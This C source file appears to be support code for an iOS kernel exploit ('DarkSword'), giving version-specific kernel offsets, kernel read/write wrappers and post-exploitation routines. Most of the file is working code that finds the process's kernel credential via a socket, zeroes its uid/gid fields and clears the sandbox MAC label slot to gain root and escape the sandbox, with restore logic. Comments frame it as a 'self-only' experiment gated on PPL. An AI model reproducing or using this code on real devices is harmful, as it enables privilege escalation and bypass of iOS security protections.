#include "SwordSupport.h"
#include "SwordExports.h"
#include "SwordTranslation.h"

#include <mach/machine.h>
#include <pthread.h>
#include <setjmp.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/sysctl.h>
#include <sys/types.h>
#include <sys/utsname.h>
#include <unistd.h>

struct kernel_primitives gPrimitives = {0};
sword_system_info_t gSystemInfo = {0};

static int g_offsets_ready = 0;
static int g_target_is_arm64e = -1; // -1 until hw.cpusubtype is known
static int g_target_profile_iphone10_5_16_7_16 = 0;
static char g_offsets_description[256] = "offsets not initialized";

static int version_at_least(unsigned major, unsigned minor, unsigned patch,
                            unsigned want_major, unsigned want_minor,
                            unsigned want_patch)
{
    if (major != want_major) return major > want_major;
    if (minor != want_minor) return minor > want_minor;
    return patch >= want_patch;
}

static jmp_buf g_abort_jmp;
static pthread_t g_abort_thread;
static volatile int g_abort_jmp_active = 0;

int sword_call_protected(sword_exploit_init_fn fn, const char *flavor)
{
    if (!fn) {
        return -1;
    }
    g_abort_thread = pthread_self();
    if (setjmp(g_abort_jmp) != 0) {
        g_abort_jmp_active = 0;
        return -1000;
    }
    g_abort_jmp_active = 1;
    int result = fn(flavor);
    g_abort_jmp_active = 0;
    return result;
}

int sword_post_run_protected(int action, char *report, size_t report_size)
{
    int (*fn)(char *, size_t) = NULL;
    switch (action) {
        case SWORD_POST_ACTION_INSPECT:
            fn = sword_post_inspect_self;
            break;
        case SWORD_POST_ACTION_UNSANDBOX:
            fn = sword_post_unsandbox_self;
            break;
        case SWORD_POST_ACTION_RESTORE:
            fn = sword_post_restore_self;
            break;
        case SWORD_POST_ACTION_VERIFY:
            fn = sword_post_verify_self;
            break;
        default:
            return -1;
    }

    g_abort_thread = pthread_self();
    if (setjmp(g_abort_jmp) != 0) {
        g_abort_jmp_active = 0;
        if (report && report_size > 0) {
            size_t used = strnlen(report, report_size - 1);
            snprintf(report + used, report_size - used,
                     "\n[!] KRW transport aborted this post-KRW action. "
                     "The app is still running; no success is claimed.\n");
        }
        return -1000;
    }
    g_abort_jmp_active = 1;
    int result = fn(report, report_size);
    g_abort_jmp_active = 0;
    return result;
}

void sword_abort(int code)
{
    fflush(stdout);
    fflush(stderr);
    if (g_abort_jmp_active && pthread_equal(pthread_self(), g_abort_thread)) {
        longjmp(g_abort_jmp, code == 0 ? 1 : code);
    }
    _exit(code);
}

static void set_default_offsets(void)
{
    // Common across all currently supported versions.
    gSystemInfo.kernelStruct.inpcb.list_next = 0x20;
    gSystemInfo.kernelStruct.inpcb.list_prev = 0x28;
    gSystemInfo.kernelStruct.inpcb.pcbinfo = 0x38;
    gSystemInfo.kernelStruct.inpcb.socket = 0x40;
    gSystemInfo.kernelStruct.inpcb.icmp6filt = 0x150;

    gSystemInfo.kernelStruct.inpcbinfo.ipi_zone = 0x68;
    gSystemInfo.kernelStruct.kalloc_type_view.kt_zv_zv_name = 0x10;

    gSystemInfo.kernelStruct.socket.proto = 0x18;
    gSystemInfo.kernelStruct.socket.usecount = 0x228;
    gSystemInfo.kernelStruct.protosw.input = 0x28;

    // Both DarkSword's original JS port and Dopamine use this static base on
    // the supported arm64/arm64e kernels. It is logged so it can be checked
    // against a kernelcache before running on an unusual build.
    gSystemInfo.kernelConstant.staticBase = 0xfffffff007004000ULL;
}

int sword_support_init(void)
{
    if (g_offsets_ready) {
        return 0;
    }

    struct utsname name;
    if (uname(&name) != 0) {
        snprintf(g_offsets_description, sizeof(g_offsets_description),
                 "uname failed; cannot select offsets");
        return -1;
    }

    unsigned major = 0, minor = 0, patch = 0;
    int parsed = sscanf(name.release, "%u.%u.%u", &major, &minor, &patch);
    if (parsed < 2) {
        snprintf(g_offsets_description, sizeof(g_offsets_description),
                 "unrecognized Darwin release: %s", name.release);
        return -1;
    }

    set_default_offsets();

    // Values mirror Dopamine's jbinfo_initialize_hardcoded_offsets() for the
    // subset used by DarkSword / ClearSword. Darwin versions are compared as
    // complete tuples; a plain `major >= 23 && minor >= 1` check would be wrong
    // for every Darwin 24.0.x or 25.0.x release.
    if (version_at_least(major, minor, patch, 22, 0, 0)) {
        gSystemInfo.kernelStruct.socket.usecount = 0x22c;
    }
    if (version_at_least(major, minor, patch, 23, 1, 0)) {
        gSystemInfo.kernelStruct.inpcb.icmp6filt = 0x148;
        gSystemInfo.kernelStruct.socket.usecount = 0x24c;
    }
    if (version_at_least(major, minor, patch, 23, 4, 0)) {
        gSystemInfo.kernelStruct.socket.proto = 0x20;
        gSystemInfo.kernelStruct.socket.usecount = 0x254;
    }
    if (version_at_least(major, minor, patch, 25, 0, 0)) {
        gSystemInfo.kernelStruct.socket.usecount = 0x23c;
    }

    cpu_subtype_t cpu_subtype = 0;
    size_t len = sizeof(cpu_subtype);
    if (sysctlbyname("hw.cpusubtype", &cpu_subtype, &len, NULL, 0) == 0) {
        g_target_is_arm64e =
            (cpu_subtype & ~CPU_SUBTYPE_MASK) == CPU_SUBTYPE_ARM64E;
        gSystemInfo.kernelConstant.pointer_mask = g_target_is_arm64e
            ? 0xffffff8000000000ULL : 0;
    } else {
        // Fail closed: the post-KRW writer must not treat an unknown target as
        // non-PPL merely because pointer_mask happens to be zero.
        g_target_is_arm64e = -1;
        gSystemInfo.kernelConstant.pointer_mask = 0;
    }

    // The translation probe and its static addresses are valid only for the
    // exact supplied target. BuildManifest.plist identifies this IPSW as
    // iOS 16.7.16 build 20H392; require that build as well as Darwin 22.6.0.
    char osversion[64] = {0};
    size_t osversion_len = sizeof(osversion);
    int have_target_build =
        sysctlbyname("kern.osversion", osversion, &osversion_len, NULL, 0) == 0;
    osversion[sizeof(osversion) - 1] = '\0';
    g_target_profile_iphone10_5_16_7_16 =
        g_target_is_arm64e == 0 &&
        strcmp(name.machine, "iPhone10,5") == 0 &&
        major == 22 && minor == 6 && patch == 0 &&
        have_target_build && strcmp(osversion, "20H392") == 0;

    snprintf(g_offsets_description, sizeof(g_offsets_description),
             "Darwin %s (%s %s): inpcb.icmp6filt=%#llx socket.usecount=%#llx "
             "socket.proto=%#llx staticBase=%#llx",
             name.release, name.machine,
             g_target_is_arm64e == 1 ? "arm64e"
                                      : (g_target_is_arm64e == 0 ? "arm64"
                                                                  : "unknown arch"),
             (unsigned long long)gSystemInfo.kernelStruct.inpcb.icmp6filt,
             (unsigned long long)gSystemInfo.kernelStruct.socket.usecount,
             (unsigned long long)gSystemInfo.kernelStruct.socket.proto,
             (unsigned long long)gSystemInfo.kernelConstant.staticBase);

    fprintf(stderr, "[sword] %s\n", g_offsets_description);
    g_offsets_ready = 1;
    return 0;
}

const char *sword_support_offsets_description(void)
{
    return g_offsets_description;
}

int kreadbuf(uint64_t kaddr, void *output, size_t size)
{
    if (!gPrimitives.kreadbuf) {
        return -1;
    }
    return gPrimitives.kreadbuf(kaddr, output, size);
}

int kwritebuf(uint64_t kaddr, const void *input, size_t size)
{
    if (!gPrimitives.kwritebuf) {
        return -1;
    }
    return gPrimitives.kwritebuf(kaddr, input, size);
}

uint64_t kread64(uint64_t va)
{
    uint64_t value = 0;
    kreadbuf(va, &value, sizeof(value));
    return value;
}

uint64_t kread_ptr(uint64_t va)
{
    return UNSIGN_PTR(kread64(va));
}

uint32_t kread32(uint64_t va)
{
    uint32_t value = 0;
    kreadbuf(va, &value, sizeof(value));
    return value;
}

uint16_t kread16(uint64_t va)
{
    uint16_t value = 0;
    kreadbuf(va, &value, sizeof(value));
    return value;
}

uint8_t kread8(uint64_t va)
{
    uint8_t value = 0;
    kreadbuf(va, &value, sizeof(value));
    return value;
}

int kwrite64(uint64_t va, uint64_t v)
{
    return kwritebuf(va, &v, sizeof(v));
}

int kwrite32(uint64_t va, uint32_t v)
{
    return kwritebuf(va, &v, sizeof(v));
}

int kwrite16(uint64_t va, uint16_t v)
{
    return kwritebuf(va, &v, sizeof(v));
}

int kwrite8(uint64_t va, uint8_t v)
{
    return kwritebuf(va, &v, sizeof(v));
}

int sword_device_supported(char *reason, size_t reason_size)
{
    struct utsname name;
    if (uname(&name) != 0) {
        snprintf(reason, reason_size, "uname failed");
        return 0;
    }

    unsigned darwin_major = 0;
    sscanf(name.release, "%u", &darwin_major);
    if (darwin_major < 22 || darwin_major > 25) {
        snprintf(reason, reason_size,
                 "Darwin %s is outside the tested iOS 16-26 offset table. "
                 "Update the offsets from the exact kernelcache before running.",
                 name.release);
        return 0;
    }

    int model = 0;
    if (sscanf(name.machine, "iPhone%d,", &model) == 1 && model >= 17) {
        snprintf(reason, reason_size,
                 "%s is an iPhone17-or-newer (A18+) target. The native "
                 "DarkSword pe_v2 and ClearSword A18 paths are not implemented "
                 "in these upstream snapshots.", name.machine);
        return 0;
    }
    if (sscanf(name.machine, "iPad%d,", &model) == 1 && model >= 16) {
        snprintf(reason, reason_size,
                 "%s is an iPad16-or-newer (A18+) target. The standalone "
                 "modules have no A18 implementation.", name.machine);
        return 0;
    }
    return 1;
}

uint64_t task_self(void)
{
    // The full Dopamine helper resolves the kernel task address. The only
    // standalone caller is the iOS 15 fallback, whose IPC-port lookup is not
    // implemented here; returning the user Mach port keeps this path inert.
    return (uint64_t)mach_task_self();
}

uint64_t task_get_ipc_port_kobject(uint64_t task, mach_port_t port)
{
    (void)task;
    (void)port;
    fprintf(stderr, "[sword] task_get_ipc_port_kobject is not available in "
                    "standalone mode (only needed by the iOS 15 fallback)\n");
    return 0;
}
// ---------------------------------------------------------------------------
// Post-KRW self inspection / unsandbox experiment
//
// The routines below deliberately operate only on the credential of the
// socket created by this process. There is no arbitrary-pid entry point. On
// arm64e devices direct writes to ucred/proc_ro/MAC-label storage are not
// safe without the matching PPL/SPTM physical-write bypass, so the write path
// is gated until such a backend explicitly marks itself ready.

#include <dirent.h>
#include <stdarg.h>

#define UCRED_SIZE                 0x80
#define UCRED_OFF_UID              0x18
#define UCRED_OFF_RUID             0x1c
#define UCRED_OFF_SVUID            0x20
#define UCRED_OFF_GROUPS           0x28
#define UCRED_OFF_RGID             0x68
#define UCRED_OFF_SVGID            0x6c
#define UCRED_OFF_LABEL            0x78
// On this kernel the MAC label zone element is 0x20 bytes. Slot 0 is at
// +0x08 and slot 1 is at +0x10, so a direct 32-byte transport read starting at
// +0x10 crosses the end of the zone object.
#define MAC_LABEL_OBJECT_SIZE      0x20
#define MAC_LABEL_OFF_SANDBOX_SLOT 0x10

static uint64_t g_krw_socket_kaddr = 0;
static uint64_t g_self_ucred = 0;
static uint64_t g_self_label = 0;
static uint8_t g_ucred_backup[UCRED_SIZE];
static uint64_t g_label_backup = 0;
static int g_have_post_backup = 0;
static int g_post_unsandboxed = 0;
static int g_ppl_bypass_ready = 0;

static void report_append(char *report, size_t report_size, const char *fmt, ...)
{
    if (!report || report_size == 0) {
        return;
    }
    size_t used = strlen(report);
    if (used >= report_size - 1) {
        return;
    }
    va_list ap;
    va_start(ap, fmt);
    vsnprintf(report + used, report_size - used, fmt, ap);
    va_end(ap);
}

static uint32_t read_le32(const uint8_t *p)
{
    uint32_t value;
    memcpy(&value, p, sizeof(value));
    return value;
}

static void write_le32(uint8_t *p, uint32_t v)
{
    memcpy(p, &v, sizeof(v));
}

static int is_kernel_pointer(uint64_t value)
{
    return (value & 0xffff000000000000ULL) == 0xffff000000000000ULL;
}

void sword_support_set_krw_socket(uint64_t socket_kaddr)
{
    if (g_krw_socket_kaddr != socket_kaddr) {
        g_krw_socket_kaddr = socket_kaddr;
        g_self_ucred = 0;
        g_self_label = 0;
        g_have_post_backup = 0;
        g_post_unsandboxed = 0;
    }
}

void sword_support_set_ppl_bypass_ready(int ready)
{
    g_ppl_bypass_ready = !!ready;
}

int sword_post_get_caps(sword_post_caps_t *caps)
{
    if (!caps) {
        return -1;
    }
    memset(caps, 0, sizeof(*caps));

    // Dopamine's own gate is equivalent: PPL bypass is required on arm64e.
    // A11 and earlier are plain arm64 and have no PPL. Unknown architecture
    // fails closed instead of accidentally treating a PPL device as arm64.
    caps->ppl_required = g_target_is_arm64e == 1;
    caps->ppl_bypass_ready = g_ppl_bypass_ready;
    caps->can_attempt_post_exploitation =
        (g_target_is_arm64e == 0) ||
        (g_target_is_arm64e == 1 && g_ppl_bypass_ready);

    if (g_target_is_arm64e < 0) {
        snprintf(caps->reason, sizeof(caps->reason),
                 "Could not determine whether the target is arm64 or arm64e. "
                 "The self-only write path is disabled (fail closed).");
    }
    else if (!caps->ppl_required) {
        snprintf(caps->reason, sizeof(caps->reason),
                 "arm64 target: no PPL. Direct KRW can be used for the "
                 "self-only credential test.");
    }
    else if (!caps->ppl_bypass_ready) {
        snprintf(caps->reason, sizeof(caps->reason),
                 "arm64e target: PPL/SPTM-protected credential and label "
                 "storage requires a target-specific PPL/SPTM bypass with a "
                 "physical-write backend; none is active.");
    }
    else {
        snprintf(caps->reason, sizeof(caps->reason),
                 "arm64e target: a PPL/SPTM backend marked itself ready. "
                 "It must also provide a write path valid for read-only "
                 "kernel allocations.");
    }
    return 0;
}

static int find_self_ucred(uint64_t *ucred_out, uint64_t *label_out,
                           uint8_t *cred_out, char *report, size_t report_size)
{
    if (!g_krw_socket_kaddr) {
        report_append(report, report_size,
                      "No KRW socket address was published by the exploit.\n");
        return -1;
    }

    uint32_t expected_uid = (uint32_t)getuid();
    uint32_t expected_gid = (uint32_t)getgid();
    uint32_t expected_pid = (uint32_t)getpid();

    // In the supported XNU layouts, so_usecount - last_pid is 0x20 and
    // last_pid - so_cred is 0x2c. Deriving the hints from the version-specific
    // usecount offset handles the sockbuf growth in iOS 17.1 and the field
    // inserted before so_proto in iOS 17.4 without confusing so_last_pid with
    // the upper half of so_cred.
    uint64_t usecount_off = gSystemInfo.kernelStruct.socket.usecount;
    int cred_hint = (int)usecount_off - 0x4c;
    int pid_hint = (int)usecount_off - 0x20;
    int pid_offset = -1;

    uint32_t pid_at_hint = 0;
    if (pid_hint >= 0 && kreadbuf(g_krw_socket_kaddr + pid_hint, &pid_at_hint,
                                  sizeof(pid_at_hint)) == 0 &&
        pid_at_hint == expected_pid) {
        pid_offset = pid_hint;
    }
    else {
        // Conservative fallback for an unexpected kernel layout. The PID is
        // only a locating hint; the candidate is still validated as a ucred
        // below before any write is considered.
        for (int off = 0x1e8; off <= 0x260; off += 4) {
            uint32_t value = 0;
            if (kreadbuf(g_krw_socket_kaddr + off, &value, sizeof(value)) == 0 &&
                value == expected_pid) {
                pid_offset = off;
                break;
            }
        }
    }

    if (pid_offset < 0) {
        report_append(report, report_size,
                      "Could not locate so_last_pid for pid %u in socket %#llx. "
                      "No write was attempted.\n", expected_pid,
                      (unsigned long long)g_krw_socket_kaddr);
        return -1;
    }

    uint64_t found_ucred = 0;
    uint64_t found_label = 0;
    int found_socket_offset = -1;
    uint8_t found_cred[UCRED_SIZE] = {0};

    for (int pass = 0; pass < 2 && !found_ucred; pass++) {
        int start = pass == 0 ? cred_hint : 0x180;
        int end = pass == 0 ? cred_hint : 0x240;
        for (int off = start; off <= end; off += 8) {
            if (off < 0 || (pass == 1 && off == cred_hint)) {
                continue;
            }

            uint64_t candidate = kread_ptr(g_krw_socket_kaddr + off);
            if (!is_kernel_pointer(candidate)) {
                continue;
            }

            uint8_t cred[UCRED_SIZE];
            if (kreadbuf(candidate, cred, sizeof(cred)) != 0) {
                continue;
            }

            uint32_t uid = read_le32(cred + UCRED_OFF_UID);
            uint32_t ruid = read_le32(cred + UCRED_OFF_RUID);
            uint32_t svuid = read_le32(cred + UCRED_OFF_SVUID);
            uint32_t gid = read_le32(cred + UCRED_OFF_GROUPS);
            uint32_t rgid = read_le32(cred + UCRED_OFF_RGID);
            uint32_t svgid = read_le32(cred + UCRED_OFF_SVGID);
            uint64_t label;
            memcpy(&label, cred + UCRED_OFF_LABEL, sizeof(label));
            label = UNSIGN_PTR(label);

            if (uid == expected_uid && ruid == expected_uid &&
                svuid == expected_uid && gid == expected_gid &&
                rgid == expected_gid && svgid == expected_gid &&
                is_kernel_pointer(label)) {
                found_ucred = candidate;
                found_label = label;
                found_socket_offset = off;
                memcpy(found_cred, cred, sizeof(found_cred));
                break;
            }
        }
    }

    if (!found_ucred) {
        report_append(report, report_size,
                      "Could not safely identify this process's ucred from "
                      "socket %#llx (expected uid=%u gid=%u pid=%u). No "
                      "write was attempted.\n",
                      (unsigned long long)g_krw_socket_kaddr,
                      expected_uid, expected_gid, expected_pid);
        return -1;
    }

    if (ucred_out) *ucred_out = found_ucred;
    if (label_out) *label_out = found_label;
    if (cred_out) memcpy(cred_out, found_cred, UCRED_SIZE);

    report_append(report, report_size,
                  "socket=%#llx so_cred_offset=%#x so_last_pid_offset=%#x "
                  "ucred=%#llx label=%#llx\n",
                  (unsigned long long)g_krw_socket_kaddr,
                  (unsigned)found_socket_offset, (unsigned)pid_offset,
                  (unsigned long long)found_ucred,
                  (unsigned long long)found_label);
    return 0;
}

static int can_list_var(void)
{
    DIR *dir = opendir("/var");
    if (!dir) {
        return 0;
    }
    closedir(dir);
    return 1;
}

static int can_write_var_tmp(void)
{
    char path[] = "/var/tmp/swordlab-post-XXXXXX";
    int fd = mkstemp(path);
    if (fd < 0) {
        return 0;
    }
    ssize_t written = write(fd, "ok\n", 3);
    close(fd);
    unlink(path);
    return written == 3;
}

static int sword_translation_read(uint64_t address, void *buffer,
                                  size_t size, void *context)
{
    (void)context;
    return kreadbuf(address, buffer, size);
}

static void probe_target_translation(uint64_t ucred,
                                     const uint8_t *cred,
                                     char *report, size_t report_size)
{
    if (!g_target_profile_iphone10_5_16_7_16) {
        report_append(report, report_size,
                      "Translation probe skipped: requires iPhone10,5 arm64, "
                      "Darwin 22.6.0, build 20H392 (iOS 16.7.16).\n");
        return;
    }

    sword_translation_request_t request = {
        .profile = SWORD_TRANSLATION_PROFILE_IPHONE10_5_16_7_16,
        .slide = kconstant(slide),
        .pointer_mask = kconstant(pointer_mask),
        .target_va = ucred,
        .expected = cred,
        .expected_size = UCRED_SIZE,
        .read = sword_translation_read,
        .read_context = NULL,
    };
    sword_translation_result_t result;
    int probe_result = sword_translation_probe(&request, &result,
                                                report, report_size);
    if (probe_result < 0) {
        report_append(report, report_size,
                      "Translation analysis unavailable; no write backend was enabled.\n");
    }
}

int sword_post_inspect_self(char *report, size_t report_size)
{
    if (!report || report_size == 0) {
        return -1;
    }
    report[0] = '\0';

    sword_post_caps_t caps;
    sword_post_get_caps(&caps);
    report_append(report, report_size,
                  "uid=%u euid=%u gid=%u egid=%u pid=%u\n%s\n",
                  getuid(), geteuid(), getgid(), getegid(), (unsigned)getpid(),
                  caps.reason);

    uint64_t ucred = 0, label = 0;
    uint8_t cred[UCRED_SIZE] = {0};
    if (find_self_ucred(&ucred, &label, cred, report, report_size) != 0) {
        return -1;
    }

    probe_target_translation(ucred, cred, report, report_size);

    report_append(report, report_size,
                  "/var readable: %s\nWrite path is gated: %s\n",
                  can_list_var() ? "yes" : "no",
                  caps.can_attempt_post_exploitation ? "no" : "yes");
    return 0;
}

static int read_mac_label_slot(uint64_t label, int slot, uint64_t *value_out)
{
    if (!value_out || slot < 0) {
        return -1;
    }
    size_t offset = (size_t)(slot + 1) * sizeof(uint64_t);
    if (offset + sizeof(uint64_t) > MAC_LABEL_OBJECT_SIZE) {
        return -1;
    }

    // DarkSword's socket transport reads in 32-byte units even when the caller
    // asks for 8 bytes. Read the whole in-bounds label object from its base
    // instead of starting a 32-byte read at label+0x10, which overflows a
    // 32-byte MAC Labels zone element and trips zone bound checks.
    uint8_t object[MAC_LABEL_OBJECT_SIZE] = {0};
    if (kreadbuf(label, object, sizeof(object)) != 0) {
        return -1;
    }
    memcpy(value_out, object + offset, sizeof(uint64_t));
    return 0;
}

int sword_post_verify_self(char *report, size_t report_size)
{
    if (!report || report_size == 0) {
        return -1;
    }
    report[0] = '\0';

    int root_ids = getuid() == 0 && geteuid() == 0 &&
                   getgid() == 0 && getegid() == 0;
    int var_read = can_list_var();
    int var_write = can_write_var_tmp();

    report_append(report, report_size,
                  "uid=%u euid=%u gid=%u egid=%u\n"
                  "root ids: %s\n"
                  "/var list: %s\n"
                  "/var/tmp create+write: %s\n",
                  getuid(), geteuid(), getgid(), getegid(),
                  root_ids ? "yes" : "no",
                  var_read ? "yes" : "no",
                  var_write ? "yes" : "no");

    int ucred_found = 0;
    int label_clear = 0;
    uint64_t ucred = 0, label = 0;
    if (find_self_ucred(&ucred, &label, NULL, report, report_size) == 0) {
        ucred_found = 1;
        uint64_t slot = 0;
        if (read_mac_label_slot(label, 1, &slot) == 0) {
            label_clear = slot == UINT64_MAX;
            report_append(report, report_size,
                          "sandbox label slot: %#llx (%s)\n",
                          (unsigned long long)slot,
                          label_clear ? "cleared" : "not cleared");
        }
        else {
            report_append(report, report_size,
                          "sandbox label slot: unavailable (read failed)\n");
        }
    }
    else {
        report_append(report, report_size,
                      "Kernel credential/label check unavailable.\n");
    }

    int flags = 0;
    if (ucred_found) flags |= SWORD_VERIFY_UCRED_FOUND;
    if (root_ids) flags |= SWORD_VERIFY_ROOT_IDS;
    if (var_read) flags |= SWORD_VERIFY_VAR_READ;
    if (var_write) flags |= SWORD_VERIFY_VAR_WRITE;
    if (label_clear) flags |= SWORD_VERIFY_LABEL_CLEAR;

    if (root_ids && var_read && var_write && label_clear) {
        report_append(report, report_size,
                      "VERDICT: root ids, filesystem access and sandbox "
                      "label all indicate unsandbox.\n");
    }
    else if (root_ids && var_read && var_write) {
        report_append(report, report_size,
                      "VERDICT: root ids and filesystem access indicate "
                      "escape, but the kernel label check was unavailable "
                      "or did not match this build's method.\n");
    }
    else if (!root_ids && !var_read && !var_write) {
        report_append(report, report_size,
                      "VERDICT: still sandboxed (uid/gid and filesystem "
                      "checks did not change).\n");
    }
    else {
        report_append(report, report_size,
                      "VERDICT: partial or unexpected state; do not treat "
                      "this as a verified unsandbox.\n");
    }
    return flags;
}

static int restore_ucred_windows(char *report, size_t report_size)
{
    if (!g_have_post_backup || !g_self_ucred) {
        return -1;
    }
    int first = kwritebuf(g_self_ucred + UCRED_OFF_UID,
                          g_ucred_backup + UCRED_OFF_UID, 0x20);
    int third = kwritebuf(g_self_ucred + 0x58,
                          g_ucred_backup + 0x58, 0x20);
    if (first != 0 || third != 0) {
        report_append(report, report_size,
                      "Failed to restore one or more ucred windows (%d, %d).\n",
                      first, third);
        return -1;
    }
    return 0;
}

int sword_post_unsandbox_self(char *report, size_t report_size)
{
    if (!report || report_size == 0) {
        return -1;
    }
    report[0] = '\0';

#if 1
// Self-only unsandbox: enabled behind the PPL/arm64e capability gate below.
// On arm64 (no PPL) direct KRW writes are sufficient; on arm64e a matching
// PPL/SPTM bypass must mark itself ready first. All MAC-label accesses are
// transport-safe: the whole 32-byte label zone object is read/written from
// its base, never as a blind 8-byte write to an interior slot (the previous
// zone-bound panic came from exactly that interior write).

    if (g_post_unsandboxed) {
        report_append(report, report_size,
                      "Post-KRW credential patch is already active.\n");
        return 0;
    }

    sword_post_caps_t caps;
    sword_post_get_caps(&caps);
    if (!caps.can_attempt_post_exploitation) {
        report_append(report, report_size, "%s\nNo write was attempted.\n",
                      caps.reason);
        return -2;
    }

    uint8_t cred[UCRED_SIZE];
    if (find_self_ucred(&g_self_ucred, &g_self_label, cred,
                        report, report_size) != 0) {
        return -3;
    }

    memcpy(g_ucred_backup, cred, UCRED_SIZE);
    g_have_post_backup = 1;

    uint8_t updated[UCRED_SIZE];
    memcpy(updated, cred, UCRED_SIZE);
    write_le32(updated + UCRED_OFF_UID, 0);
    write_le32(updated + UCRED_OFF_RUID, 0);
    write_le32(updated + UCRED_OFF_SVUID, 0);
    write_le32(updated + UCRED_OFF_GROUPS, 0);
    write_le32(updated + UCRED_OFF_RGID, 0);
    write_le32(updated + UCRED_OFF_SVGID, 0);

    // Only touch the POSIX credential windows. Never write the SMR/refcount
    // header at ucred+0x00 or the MAC-label pointer at ucred+0x78.
    int first = kwritebuf(g_self_ucred + UCRED_OFF_UID,
                          updated + UCRED_OFF_UID, 0x20);
    int third = kwritebuf(g_self_ucred + 0x58,
                          updated + 0x58, 0x20);
    if (first != 0 || third != 0) {
        report_append(report, report_size,
                      "Credential write failed (%d, %d); restoring.\n",
                      first, third);
        restore_ucred_windows(report, report_size);
        g_have_post_backup = 0;
        return -4;
    }

    if (getuid() != 0 || getgid() != 0) {
        report_append(report, report_size,
                      "uid/gid write did not take effect (uid=%u gid=%u); "
                      "restoring.\n", getuid(), getgid());
        restore_ucred_windows(report, report_size);
        g_have_post_backup = 0;
        return -5;
    }

    // Transport-safe label update. The socket transport issues 32-byte kernel
    // accesses, so a bare 8-byte read/write at label+0x10 overflows the 32-byte
    // MAC-label zone object and trips zone bound checks. Read the whole object
    // from its base, modify slot 1 in userspace, and write the whole object back.
    uint8_t label_obj[MAC_LABEL_OBJECT_SIZE] = {0};
    if (kreadbuf(g_self_label, label_obj, sizeof(label_obj)) != 0) {
        report_append(report, report_size,
                      "MAC label object read failed; restoring ucred.\n");
        restore_ucred_windows(report, report_size);
        g_have_post_backup = 0;
        return -6;
    }
    memcpy(&g_label_backup, label_obj + MAC_LABEL_OFF_SANDBOX_SLOT,
           sizeof(g_label_backup));

    uint64_t unsandboxed_value = UINT64_MAX;
    memcpy(label_obj + MAC_LABEL_OFF_SANDBOX_SLOT, &unsandboxed_value,
           sizeof(unsandboxed_value));
    if (kwritebuf(g_self_label, label_obj, sizeof(label_obj)) != 0) {
        report_append(report, report_size,
                      "MAC sandbox-slot write failed; restoring ucred.\n");
        restore_ucred_windows(report, report_size);
        g_have_post_backup = 0;
        return -6;
    }

    uint64_t label_check = 0;
    if (read_mac_label_slot(g_self_label, 1, &label_check) != 0) {
        label_check = 0;
    }
    int var_ok = can_list_var();
    int write_ok = can_write_var_tmp();
    g_post_unsandboxed = 1;

    report_append(report, report_size,
                  "uid=%u gid=%u label_slot=%#llx /var=%s /var/tmp write=%s\n",
                  getuid(), getgid(),
                  (unsigned long long)label_check,
                  var_ok ? "readable" : "denied",
                  write_ok ? "ok" : "denied");

    if (label_check != UINT64_MAX) {
        report_append(report, report_size,
                      "Sandbox slot readback did not match -1.\n");
        return 1;
    }
    if (!var_ok || !write_ok) {
        report_append(report, report_size,
                      "Credential/label writes landed, but the filesystem "
                      "probe still failed. Another sandbox/profile gate may "
                      "be involved.\n");
        return 1;
    }

    report_append(report, report_size,
                  "Self-only root + unsandbox probe succeeded. Use Restore "
                  "before relaunching if you do not want to keep this state.\n");
    return 0;
}

#endif

int sword_post_restore_self(char *report, size_t report_size)
{
    if (!report || report_size == 0) {
        return -1;
    }
    report[0] = '\0';

    if (!g_have_post_backup || !g_self_ucred) {
        report_append(report, report_size, "No post-KRW backup is active.\n");
        return -1;
    }

    if (g_post_unsandboxed && g_self_label) {
        // Transport-safe restore: rewrite the whole 32-byte label object from
        // its base rather than issuing an 8-byte write to an interior slot.
        uint8_t label_obj[MAC_LABEL_OBJECT_SIZE] = {0};
        if (kreadbuf(g_self_label, label_obj, sizeof(label_obj)) == 0) {
            memcpy(label_obj + MAC_LABEL_OFF_SANDBOX_SLOT, &g_label_backup,
                   sizeof(g_label_backup));
            if (kwritebuf(g_self_label, label_obj, sizeof(label_obj)) != 0) {
                report_append(report, report_size,
                              "Failed to restore the original MAC label slot.\n");
            }
        } else {
            report_append(report, report_size,
                          "Failed to read MAC label object for restore.\n");
        }
    }

    restore_ucred_windows(report, report_size);
    g_have_post_backup = 0;
    g_post_unsandboxed = 0;

    report_append(report, report_size,
                  "Restore requested: uid=%u gid=%u /var=%s\n",
                  getuid(), getgid(), can_list_var() ? "readable" : "denied");
    return 0;
}
